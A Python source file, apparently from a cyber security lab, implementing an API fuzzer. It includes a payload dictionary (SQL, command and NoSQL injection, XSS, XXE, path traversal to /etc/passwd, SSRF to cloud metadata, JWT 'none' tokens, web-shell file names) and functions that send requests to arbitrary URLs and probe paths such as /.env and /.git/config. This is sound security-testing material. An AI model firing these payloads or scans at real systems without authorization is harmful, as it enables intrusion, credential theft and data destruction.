#!/usr/bin/env python3
"""API fuzzer — parameter injection, endpoint discovery, and payload generator.

L4 Cyber Security Lab — Python Assisted Tools
"""
import json, sys, random, string
from datetime import datetime, timezone
from urllib.request import Request, urlopen
from urllib.error import URLError, HTTPError

INJECTION_PAYLOADS = {
    "sqli": ["' OR 1=1--", "' UNION SELECT NULL--", "1' AND 1=1--", "admin'--", "'; DROP TABLE users--"],
    "xss": ['<script>alert(1)</script>', '"><script>alert(1)</script>', '"><img src=x onerror=alert(1)>'],
    "command": ["; ls -la", "| whoami", "`id`", "$(cat /etc/passwd)", "& ping -c 1 127.0.0.1"],
    "path_traversal": ["../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "%2e%2e%2f%2e%2e%2fetc/passwd"],
    "nosqli": ['{"$ne": null}', '{"$gt": ""}', "'; return ''; var foo='"],
    "ldapi": ["*)(uid=*))(|(uid=*", "*)(|(cn=*"],
    "xxe": ['<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>'],
    "ssrf": ["http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080", "http://localhost:22"],
    "jwt_none": ["eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.", "eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFkbWluIiwicm9sZSI6ImFkbWluIn0."],
    "file_upload": ["shell.php", "shell.php5", "shell.php%00.jpg", "shell.asp;.jpg", "test.html"],
}

COMMON_PARAMS = ["id", "user", "admin", "token", "key", "api", "query", "search", "file", "path",
    "url", "redirect", "next", "page", "limit", "offset", "order", "sort", "debug", "test",
    "email", "password", "pass", "name", "cmd", "exec", "action", "method", "type"]

def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

def generate_fuzz_payloads(fuzz_type: str = "sqli", count: int = 5) -> list[str]:
    """Generate fuzz payloads for a given injection type."""
    payloads = INJECTION_PAYLOADS.get(fuzz_type, [])
    if count < len(payloads):
        return random.sample(payloads, count)
    return payloads

def fuzz_url(url: str, param: str, payloads: list[str] = None) -> list[dict]:
    """Generate fuzzed URLs for testing."""
    if payloads is None:
        payloads = generate_fuzz_payloads("sqli", 3)
    results = []
    separator = "&" if "?" in url else "?"
    for payload in payloads:
        from urllib.parse import quote_plus
        fuzzed_url = f"{url}{separator}{param}={quote_plus(payload)}"
        results.append({"url": fuzzed_url, "param": param, "payload": payload})
    return results

def test_endpoint(url: str, method: str = "GET", headers: dict = None, body: str = None) -> dict:
    """Test a single endpoint and return response info."""
    if headers is None:
        headers = {"User-Agent": "LightCode4-CyberLab/1.0"}
    try:
        data = body.encode() if body else None
        req = Request(url, data=data, method=method.upper(), headers=headers)
        resp = urlopen(req, timeout=5)
        body_text = resp.read().decode("utf-8", errors="replace")[:500]
        timing = resp.headers.get("X-Response-Time", "") or ""
        result = {
            "url": url,
            "status": resp.status,
            "content_length": len(body_text),
            "content_type": resp.headers.get("Content-Type", ""),
            "server": resp.headers.get("Server", ""),
            "body_preview": body_text[:200],
        }
        resp.close()
        return result
    except HTTPError as e:
        body_text = e.read().decode("utf-8", errors="replace")[:200] if e.fp else ""
        return {"url": url, "status": e.code, "body_preview": body_text}
    except Exception as e:
        return {"url": url, "error": str(e)}

def scan_endpoints(base_url: str, common_paths: list[str] = None) -> list[dict]:
    """Scan common API endpoints on a base URL."""
    if common_paths is None:
        common_paths = [
            "/api", "/api/v1", "/api/v2", "/graphql", "/swagger.json", "/api-docs",
            "/health", "/healthz", "/status", "/metrics", "/info",
            "/login", "/auth", "/token", "/oauth/token",
            "/admin", "/users", "/config", "/debug", "/test",
            "/.env", "/robots.txt", "/sitemap.xml",
            "/.git/config", "/wp-admin", "/admin.php",
            "/api/users", "/api/admin", "/api/config",
            "/v1", "/v2", "/v1/users", "/v2/users",
            "/openapi.json", "/docs", "/redoc",
        ]
    results = []
    for path in common_paths:
        url = base_url.rstrip("/") + path
        result = test_endpoint(url)
        if "error" not in result:
            results.append(result)
    return results

def main():
    if len(sys.argv) < 2:
        print(json.dumps({"ok": False, "error": "Usage: api_fuzzer_assist.py <action> [args]"}, indent=2)); sys.exit(1)
    action = sys.argv[1]
    try: extra = json.loads(sys.argv[2]) if len(sys.argv) > 2 else {}
    except: extra = {}
    if action == "payloads":
        fuzz_type = extra.get("type", "sqli")
        count = extra.get("count", 5)
        print(json.dumps({"ok": True, "action": "payloads", "type": fuzz_type, "payloads": generate_fuzz_payloads(fuzz_type, count), "ts": now_iso()}, indent=2))
    elif action == "fuzz-url":
        url = extra.get("url", "")
        param = extra.get("param", "id")
        if not url: print(json.dumps({"ok": False, "error": "url required"})); return
        payloads = generate_fuzz_payloads(extra.get("type", "sqli"), extra.get("count", 3))
        results = fuzz_url(url, param, payloads)
        print(json.dumps({"ok": True, "action": "fuzz-url", "fuzzed_urls": results, "ts": now_iso()}, indent=2))
    elif action == "test-endpoint":
        url = extra.get("url", "")
        if not url: print(json.dumps({"ok": False, "error": "url required"})); return
        method = extra.get("method", "GET")
        print(json.dumps({"ok": True, "action": "test-endpoint", **test_endpoint(url, method), "ts": now_iso()}, indent=2))
    elif action == "scan-paths":
        url = extra.get("url", "")
        if not url: print(json.dumps({"ok": False, "error": "url required"})); return
        print(json.dumps({"ok": True, "action": "scan-paths", "results": scan_endpoints(url), "ts": now_iso()}, indent=2))
    elif action == "list-types":
        print(json.dumps({"ok": True, "action": "list-types", "injection_types": list(INJECTION_PAYLOADS.keys()), "ts": now_iso()}, indent=2))
    else:
        print(json.dumps({"ok": False, "error": f"Unknown action: {action}"}, indent=2))

if __name__ == "__main__":
    main()